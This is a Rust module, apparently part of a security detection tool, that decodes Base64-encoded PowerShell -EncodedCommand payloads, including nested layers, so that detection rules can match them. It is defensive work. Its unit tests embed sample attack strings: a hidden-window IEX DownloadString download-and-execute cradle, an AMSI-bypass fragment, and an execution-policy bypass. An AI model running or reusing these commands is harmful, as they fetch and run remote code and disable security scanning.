//! PowerShell `-EncodedCommand` 解码（对标 Defender / Elastic 的「先解码再匹配」）
//! / Decode PowerShell -EncodedCommand payloads before rule matching
//!
//! 攻击者把下载执行、AMSI 绕过、关闭 Defender 等脚本用 Base64(UTF-16LE) 包起来，
//! 命令行上只剩一串乱码，按子串匹配的规则全部失效。这里把载荷还原成明文，
//! 交给同一套规则再看一遍；解出来的脚本里若还套着 `-enc`，最多再拆两层。

use base64::engine::general_purpose::{GeneralPurpose, GeneralPurposeConfig};
use base64::engine::{DecodePaddingMode, Engine};

const FULL: &str = "encodedcommand";
const MAX_DEPTH: usize = 3;

/// 命令行里 PowerShell 编码载荷还原出的明文；不是 PowerShell 或解不出来时返回 None
pub fn decode_encoded_command(cmd: &str) -> Option<String> {
    let mut out: Vec<String> = Vec::new();
    let mut current = cmd.to_string();
    for _ in 0..MAX_DEPTH {
        match decode_once(&current) {
            Some(text) => {
                out.push(text.clone());
                current = text;
            }
            None => break,
        }
    }
    if out.is_empty() {
        None
    } else {
        Some(out.join(" | "))
    }
}

fn decode_once(cmd: &str) -> Option<String> {
    let low = cmd.to_ascii_lowercase();
    if !(low.contains("powershell") || low.contains("pwsh")) {
        return None;
    }
    let tokens: Vec<&str> = cmd.split_whitespace().collect();
    for (i, tok) in tokens.iter().enumerate() {
        if !is_encoded_param(tok) {
            continue;
        }
        let Some(value) = tokens.get(i + 1) else { continue };
        if let Some(text) = decode_payload(value) {
            return Some(text);
        }
    }
    None
}

/// PowerShell 接受参数名的任意无歧义前缀：-e / -en / -enc / … / -EncodedCommand，另有别名 -ec；
/// 前缀可用 `-`、`/` 或 Office 粘贴进来的长横线
fn is_encoded_param(tok: &str) -> bool {
    let name = tok.trim_start_matches(['-', '/', '\u{2013}', '\u{2014}']);
    if name.len() == tok.len() || name.is_empty() {
        return false;
    }
    let name = name.to_ascii_lowercase();
    name == "ec" || FULL.starts_with(&name)
}

fn decode_payload(raw: &str) -> Option<String> {
    let value = raw.trim_matches(['"', '\'', '`']);
    if value.len() < 8 || !value.bytes().all(|b| b.is_ascii_alphanumeric() || matches!(b, b'+' | b'/' | b'=')) {
        return None;
    }
    let engine = GeneralPurpose::new(
        &base64::alphabet::STANDARD,
        GeneralPurposeConfig::new().with_decode_padding_mode(DecodePaddingMode::Indifferent),
    );
    let bytes = engine.decode(value).ok()?;
    if bytes.len() < 2 {
        return None;
    }
    let units: Vec<u16> = bytes.chunks_exact(2).map(|c| u16::from_le_bytes([c[0], c[1]])).collect();
    let text = String::from_utf16_lossy(&units);
    let total = text.chars().count();
    let ascii = text
        .chars()
        .filter(|c| c.is_ascii_graphic() || matches!(c, ' ' | '\n' | '\r' | '\t'))
        .count();
    // 真脚本以 ASCII 为主（中文只出现在少量字符串里）；随机字节按 UTF-16 解出来是一片生僻字
    if total == 0 || ascii * 10 < total * 6 {
        return None;
    }
    Some(text.trim_matches('\0').trim().to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    fn enc(script: &str) -> String {
        let bytes: Vec<u8> = script.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        base64::engine::general_purpose::STANDARD.encode(bytes)
    }

    #[test]
    fn decodes_every_parameter_spelling() {
        let payload = enc("IEX (New-Object Net.WebClient).DownloadString('http://x/a')");
        for flag in ["-enc", "-e", "-EncodedCommand", "/ec", "-ENCODEDCOMMAND", "-en", "\u{2013}enc"] {
            let cmd = format!("powershell.exe -nop -w hidden {flag} {payload}");
            let text = decode_encoded_command(&cmd).unwrap_or_else(|| panic!("{flag}"));
            assert!(text.contains("DownloadString"), "{flag}: {text}");
        }
    }

    #[test]
    fn tolerates_quotes_and_missing_padding() {
        let payload = enc("Get-Date;");
        let stripped = payload.trim_end_matches('=');
        assert_eq!(decode_encoded_command(&format!("pwsh -enc \"{stripped}\"")).as_deref(), Some("Get-Date;"));
    }

    #[test]
    fn unwraps_nested_layers() {
        let inner = enc("[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')");
        let outer = enc(&format!("powershell -enc {inner}"));
        let text = decode_encoded_command(&format!("powershell -e {outer}")).unwrap();
        assert!(text.contains("AmsiUtils"), "{text}");
    }

    #[test]
    fn ignores_non_powershell_and_other_parameters() {
        let payload = enc("Get-Date");
        assert!(decode_encoded_command(&format!("python -e {payload}")).is_none());
        // -ExecutionPolicy / -ep 不是编码参数
        assert!(decode_encoded_command("powershell -ep bypass -file a.ps1").is_none());
        assert!(decode_encoded_command("powershell -executionpolicy bypass -f x").is_none());
        // 随机 ASCII Base64（非 UTF-16 脚本）不当成载荷
        let junk = base64::engine::general_purpose::STANDARD.encode(b"\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a");
        assert!(decode_encoded_command(&format!("powershell -enc {junk}")).is_none());
    }
}
